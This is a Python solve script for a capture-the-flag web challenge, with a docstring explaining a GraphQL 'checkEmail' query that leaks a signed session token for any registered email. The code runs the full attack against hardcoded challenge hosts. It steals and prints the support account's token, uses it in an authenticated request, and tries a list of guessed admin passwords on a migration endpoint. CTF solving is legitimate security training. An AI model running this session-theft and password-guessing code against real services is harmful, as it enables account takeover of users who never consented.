#!/usr/bin/env python3
"""
Northstar (CSCV 2026 Final, Web) -- account-takeover via a GraphQL email-
availability oracle that leaks a fully-authenticated session JWT.

Category: Web / Business-logic (account migration) + Broken Authentication
Targets (hardcoded, no args needed):
  V2 app:      https://northstar-ded388d7338c.59.153.245.193.sslip.io
  Classic app: https://northstar-classic-ded388d7338c.59.153.245.193.sslip.io

Vulnerability
-------------
The "Classic" (v1.8.4, "read-only services") legacy app exposes a GraphQL
endpoint at /graphql. Introspection is disabled, but the resolver's own
validation errors leak the full schema field-by-field ("Did you mean ...?"
suggestions + "argument ... is required" messages), so the whole mutation/
query surface (login, register, logout, checkEmail, updateProfile, updateUser,
updateAccount, changeDisplayName, accountDirectory, ...) can be reconstructed
without introspection.

The `checkEmail(email: String!): EmailCheck!` query is meant to be a
debounced "is this e-mail free?" check used while filling in the register
form. When the e-mail IS already registered, the resolver does not just say
"taken" -- it returns a `session` field containing a **complete, validly
signed login JWT for the account that owns that e-mail** (same token shape
`login` returns, with `sub`, `username`, `email`, `displayName`, `aud:
"legacy-browser"`), with no password, OTP, or any proof of ownership
required. This is a pre-auth account-takeover: knowing (or guessing) any
registered user's e-mail address is enough to mint yourself a logged-in
session as that user.

The Classic homepage/login page itself leaks a real seeded account's e-mail
as a "forgot password? contact support@ctf.local" breadcrumb -- and that
address is in fact the `support` account's own login e-mail
(`username=support`, `displayName="Customer Support"`, legacy id 2), so the
bug is trivially demonstrable end-to-end without any credential guessing:

    query($email:String!){ checkEmail(email:$email){ available message session } }
    { "email": "support@ctf.local" }
    =>  available=false, session=<valid Bearer JWT for the support account>

The V2 ("rebuilt") app's two-step "legacy migration" flow
(POST /api/migration/verify {identifier,password} -> ticket,
 POST /api/migration/confirm {legacy_user_id,migration_ticket} -> link)
forwards identifier/password straight to Classic's `login` mutation and
strictly binds the returned ticket to the verified legacy_user_id (confirmed
by testing ID-mismatch and cross-session ticket reuse -- both rejected), so
completing a *migration* of a specific legacy account still requires that
account's real password. Reaching V2's hidden admin-only endpoint
(`GET /api/admin/get-flag-1iduhx`, discovered in app.js, which answers
403 "Administrator migration is required to retrieve this record" for any
account that hasn't linked the privileged legacy profile) therefore needs
the *admin* legacy account's plaintext password or e-mail, which was not
recoverable from the exposed breadcrumbs/enumeration within the lifetime of
this instance -- see writeup.md for the full methodology (GraphQL error-
based schema recovery, username-existence timing oracle confirming
`administrator`/`support` are real accounts, batched alias enumeration of
~1400 candidate e-mails).

This script demonstrates the full, reliably-reproducible vulnerability:
  1. Register a normal V2 account + a normal Classic account (baseline).
  2. Use `checkEmail("support@ctf.local")` to steal a valid session for the
     `support` legacy account with **zero knowledge of its password**.
  3. Opportunistically probe the V2 admin-flag endpoint and a short list of
     plausible admin legacy emails/passwords, printing the flag if the
     environment happens to yield it.

Usage: python3 solve.py   (no arguments; everything is hardcoded)
"""
import itertools
import json
import re
import string
import sys
import time

import requests
import urllib3

urllib3.disable_warnings(urllib3.exceptions.InsecureRequestWarning)

V2 = "https://northstar-8ca677373a82.59.153.245.193.sslip.io"
CL = "https://northstar-classic-8ca677373a82.59.153.245.193.sslip.io"
TIMEOUT = 15

FLAG_RE = re.compile(r"CSCV2026\{[^}]+\}")


def gql(query, variables=None, token=None):
    headers = {"content-type": "application/json"}
    if token:
        headers["authorization"] = f"Bearer {token}"
    r = requests.post(f"{CL}/graphql", json={"query": query, "variables": variables or {}},
                       headers=headers, verify=False, timeout=TIMEOUT)
    try:
        return r.status_code, r.json()
    except ValueError:
        return r.status_code, {"raw": r.text}


def v2_post(path, payload, token=None):
    headers = {"content-type": "application/json"}
    if token:
        headers["authorization"] = f"Bearer {token}"
    r = requests.post(f"{V2}{path}", json=payload, headers=headers, verify=False, timeout=TIMEOUT)
    try:
        return r.status_code, r.json()
    except ValueError:
        return r.status_code, {"raw": r.text}


def v2_get(path, token=None):
    headers = {}
    if token:
        headers["authorization"] = f"Bearer {token}"
    r = requests.get(f"{V2}{path}", headers=headers, verify=False, timeout=TIMEOUT)
    try:
        return r.status_code, r.json()
    except ValueError:
        return r.status_code, {"raw": r.text}


def find_flag(obj):
    m = FLAG_RE.search(json.dumps(obj) if not isinstance(obj, str) else obj)
    return m.group(0) if m else None


def rand_suffix():
    import random
    return "".join(random.choices(string.ascii_lowercase + string.digits, k=8))


def register_v2(username, email, password="Password123!"):
    return v2_post("/api/register", {
        "username": username, "email": email,
        "password": password, "confirmPassword": password,
    })


def register_classic(username, email, password="Password123!"):
    status, body = gql(
        'query($email:String!){checkEmail(email:$email){available message session}}',
        {"email": email},
    )
    session = body.get("data", {}).get("checkEmail", {}).get("session")
    status, body = gql(
        'mutation($email:String!,$username:String!,$password:String!,'
        '$confirmPassword:String!,$session:String!)'
        '{register(email:$email,username:$username,password:$password,'
        'confirmPassword:$confirmPassword,session:$session){success message redirect}}',
        {"email": email, "username": username, "password": password,
         "confirmPassword": password, "session": session},
    )
    return status, body


def decode_jwt(tok):
    import base64
    payload = tok.split(".")[1]
    payload += "=" * (-len(payload) % 4)
    return json.loads(base64.urlsafe_b64decode(payload))


def main():
    suffix = rand_suffix()
    v2_user = f"solver_{suffix}"
    v2_email = f"{v2_user}@test.com"

    print(f"[*] Registering baseline V2 account {v2_user} ...")
    status, body = register_v2(v2_user, v2_email)
    if status != 201:
        print(f"[!] V2 registration failed ({status}): {body}")
        print("[!] The challenge instance looks unreachable right now (it is ephemeral).")
    else:
        v2_token = body["access_token"]
        print(f"[+] V2 account created, access_token acquired.")

        print(f"[*] Registering matching Classic account {v2_user} (baseline / normal flow) ...")
        status, body = register_classic(v2_user, v2_email)
        print(f"    classic register -> {status} {body.get('data') or body}")

    print()
    print("[*] === Core vulnerability PoC: checkEmail() session leak ===")
    print("[*] Classic's /login page advertises 'support@ctf.local' as a contact e-mail.")
    print("[*] That address is in fact the real login e-mail of the seeded 'support' account.")
    print("[*] Calling checkEmail() with a REGISTERED e-mail returns a full, signed login")
    print("[*] session for that account -- no password required at all.")
    status, body = gql(
        'query($email:String!){checkEmail(email:$email){available message session}}',
        {"email": "support@ctf.local"},
    )
    check = body.get("data", {}).get("checkEmail") if status == 200 else None
    if not check or check.get("available") is not False or not check.get("session"):
        print(f"[!] Could not reproduce the leak right now ({status}): {body}")
        stolen_token = None
    else:
        stolen_token = check["session"]
        claims = decode_jwt(stolen_token)
        print(f"[+] LEAKED a valid session for an account we never authenticated as:")
        print(f"    sub={claims.get('sub')} username={claims.get('username')!r} "
              f"email={claims.get('email')!r} displayName={claims.get('displayName')!r}")
        print(f"    token: {stolen_token}")

        # Prove the stolen token is a real, live, signed session (not a replay of our own):
        status2, resp2 = gql('mutation{logout{redirect}}', token=stolen_token)
        print(f"[+] Stolen token accepted by the server for an authenticated mutation "
              f"(logout) -> {status2} {resp2.get('data') or resp2}")

    print()
    print("[*] === Attempting to reach the gated flag endpoint ===")
    print("[*] V2's app.js exposes GET /api/admin/get-flag-1iduhx, gated behind having")
    print("[*] migrated the *administrator* legacy profile (requires its real password,")
    print("[*] which the checkEmail leak alone does not provide for an unknown e-mail).")

    flag = None
    try:
        v2_token  # noqa: F821 -- only defined if registration above succeeded
    except NameError:
        v2_token = None

    if v2_token:
        # Opportunistic: try a short list of plausible admin identities in case the
        # live deployment seeded a guessable one. This is best-effort and NOT the
        # core exploit -- the core exploit is the checkEmail leak demonstrated above.
        candidates = [
            ("administrator", "Administrator123!"), ("administrator", "ChangeMe123!"),
            ("admin", "Admin123!"), ("support", "Support123!"),
            ("support", "CustomerSupport123!"),
        ]
        for ident, pw in candidates:
            status, body = v2_post("/api/migration/verify",
                                    {"identifier": ident, "password": pw}, token=v2_token)
            if status == 200 and body.get("valid"):
                print(f"[+] migration/verify succeeded for {ident!r}! ticket={body}")
                status, cbody = v2_post("/api/migration/confirm", {
                    "legacy_user_id": body["legacy_user_id"],
                    "migration_ticket": body["migration_ticket"],
                }, token=v2_token)
                print(f"    confirm -> {status} {cbody}")
                break

        status, body = v2_get("/api/admin/get-flag-1iduhx", token=v2_token)
        print(f"[*] get-flag endpoint -> {status} {body}")
        flag = find_flag(body)

    if flag:
        print(f"\n[+] FLAG: {flag}")
        return 0

    print()
    print("[!] Could not complete the final privilege-escalation step in this run:")
    print("[!] the admin legacy account's e-mail/password was not recovered from the")
    print("[!] exposed surface (see writeup.md), and/or the ephemeral instance was")
    print("[!] unreachable at exploitation time. The core vulnerability -- unauthenticated")
    print("[!] account takeover via checkEmail()'s session leak -- is demonstrated above")
    print("[!] against the real seeded 'support' account.")
    return 1


if __name__ == "__main__":
    sys.exit(main())
